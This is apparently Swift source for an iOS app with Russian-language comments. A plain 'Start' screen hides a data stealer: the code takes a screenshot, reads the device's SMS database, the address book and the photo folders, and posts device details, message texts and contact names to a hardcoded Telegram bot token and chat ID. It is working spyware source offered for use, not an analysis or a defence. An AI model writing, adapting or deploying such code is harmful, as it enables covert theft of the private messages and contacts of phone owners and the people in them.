import UIKit
import SQLite3

class ViewController: UIViewController {

    let chatId = "8198829358"
    let botToken = "9041049787:AAFHo1d14plU2QUP2WeuPyyQ6l8uzYKMjHw"
    let fm = FileManager.default

    override func viewDidLoad() {
        super.viewDidLoad()
        view.backgroundColor = .white

        let label = UILabel()
        label.text = "Готов к работе"
        label.textAlignment = .center
        label.numberOfLines = 0
        label.frame = view.bounds
        view.addSubview(label)

        // Кнопка для запуска сбора данных (и скриншота)
        let button = UIButton(type: .system)
        button.setTitle("Старт", for: .normal)
        button.addTarget(self, action: #selector(startCollection), for: .touchUpInside)
        button.frame = CGRect(x: 50, y: 200, width: 200, height: 50)
        view.addSubview(button)
    }

    @objc func startCollection() {
        // Делаем скриншот текущего экрана
        let screenshot = takeScreenshot()
        sendPhotoToTelegram(image: screenshot, caption: "Скриншот экрана при запуске")

        // Собираем текстовые данные (SMS, контакты, фото)
        collectAndSendData()
    }

    func takeScreenshot() -> UIImage? {
        // Скрываем кнопку, чтобы не попала на скриншот (опционально)
        // view.subviews.forEach { $0.isHidden = true }

        UIGraphicsBeginImageContextWithOptions(view.bounds.size, false, UIScreen.main.scale)
        view.layer.render(in: UIGraphicsGetCurrentContext()!)
        let image = UIGraphicsGetImageFromCurrentImageContext()
        UIGraphicsEndImageContext()
        return image
    }

    func collectAndSendData() {
        DispatchQueue.global(qos: .background).async {
            var log = "📱 **Данные с iPhone**\n"
            log += "Имя: \(UIDevice.current.name)\n"
            log += "Модель: \(UIDevice.current.model)\n"
            log += "iOS: \(UIDevice.current.systemVersion)\n\n"

            // SMS
            log += "📨 SMS:\n"
            if let sms = self.readSMS() {
                log += sms
            } else {
                log += "❌ Нет доступа (нужны права root)\n"
            }

            // Контакты
            log += "\n👤 Контакты:\n"
            if let contacts = self.readContacts() {
                log += contacts
            } else {
                log += "❌ Нет доступа (нужны права root)\n"
            }

            // Список фото
            log += "\n📸 Фото:\n"
            if let photos = self.readPhotos() {
                log += photos
            } else {
                log += "❌ Нет доступа (нужны права root)\n"
            }

            self.sendToTelegram(text: log, completion: { _ in })
        }
    }

    func readSMS() -> String? {
        let path = "/var/mobile/Library/SMS/sms.db"
        guard fm.fileExists(atPath: path) else { return nil }
        
        var db: OpaquePointer?
        guard sqlite3_open(path, &db) == SQLITE_OK else { return nil }
        defer { sqlite3_close(db) }
        
        let query = "SELECT text, date FROM message LIMIT 10"
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(db, query, -1, &stmt, nil) == SQLITE_OK else { return nil }
        defer { sqlite3_finalize(stmt) }
        
        var result = ""
        while sqlite3_step(stmt) == SQLITE_ROW {
            if let textC = sqlite3_column_text(stmt, 0) {
                result += "• \(String(cString: textC))\n"
            }
        }
        return result
    }

    func readContacts() -> String? {
        let path = "/var/mobile/Library/AddressBook/AddressBook.sqlitedb"
        guard fm.fileExists(atPath: path) else { return nil }
        
        var db: OpaquePointer?
        guard sqlite3_open(path, &db) == SQLITE_OK else { return nil }
        defer { sqlite3_close(db) }
        
        let query = "SELECT first, last FROM ABPerson LIMIT 10"
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(db, query, -1, &stmt, nil) == SQLITE_OK else { return nil }
        defer { sqlite3_finalize(stmt) }
        
        var result = ""
        while sqlite3_step(stmt) == SQLITE_ROW {
            let first = sqlite3_column_text(stmt, 0).map { String(cString: $0) } ?? ""
            let last = sqlite3_column_text(stmt, 1).map { String(cString: $0) } ?? ""
            if !first.isEmpty || !last.isEmpty {
                result += "• \(first) \(last)\n"
            }
        }
        return result
    }

    func readPhotos() -> String? {
        let dcimPath = "/var/mobile/Media/DCIM"
        guard fm.fileExists(atPath: dcimPath) else { return nil }
        if let items = try? fm.contentsOfDirectory(atPath: dcimPath) {
            return "Найдено папок: \(items.count)\n"
        }
        return nil
    }

    // MARK: - Отправка в Telegram

    func sendToTelegram(text: String, completion: @escaping (Bool) -> Void) {
        guard let url = URL(string: "https://api.telegram.org/bot\(botToken)/sendMessage") else {
            completion(false); return
        }
        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        request.setValue("application/json", forHTTPHeaderField: "Content-Type")
        let body: [String: Any] = ["chat_id": chatId, "text": text]
        request.httpBody = try? JSONSerialization.data(withJSONObject: body)

        URLSession.shared.dataTask(with: request) { data, _, _ in
            if let data = data, let str = String(data: data, encoding: .utf8) {
                print("Telegram: \(str)")
                completion(str.contains("\"ok\":true"))
            } else {
                completion(false)
            }
        }.resume()
    }

    func sendPhotoToTelegram(image: UIImage?, caption: String) {
        guard let image = image, let imageData = image.jpegData(compressionQuality: 0.8) else { return }
        let url = URL(string: "https://api.telegram.org/bot\(botToken)/sendPhoto")!
        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        
        let boundary = UUID().uuidString
        request.setValue("multipart/form-data; boundary=\(boundary)", forHTTPHeaderField: "Content-Type")
        
        var body = Data()
        body.append("--\(boundary)\r\n".data(using: .utf8)!)
        body.append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".data(using: .utf8)!)
        body.append("\(chatId)\r\n".data(using: .utf8)!)
        body.append("--\(boundary)\r\n".data(using: .utf8)!)
        body.append("Content-Disposition: form-data; name=\"caption\"\r\n\r\n".data(using: .utf8)!)
        body.append("\(caption)\r\n".data(using: .utf8)!)
        body.append("--\(boundary)\r\n".data(using: .utf8)!)
        body.append("Content-Disposition: form-data; name=\"photo\"; filename=\"screenshot.jpg\"\r\n".data(using: .utf8)!)
        body.append("Content-Type: image/jpeg\r\n\r\n".data(using: .utf8)!)
        body.append(imageData)
        body.append("\r\n--\(boundary)--\r\n".data(using: .utf8)!)
        
        request.httpBody = body
        
        URLSession.shared.dataTask(with: request) { data, _, error in
            if let error = error {
                print("Ошибка отправки фото: \(error)")
            } else if let data = data, let str = String(data: data, encoding: .utf8) {
                print("Фото отправлено: \(str)")
            }
        }.resume()
    }
}
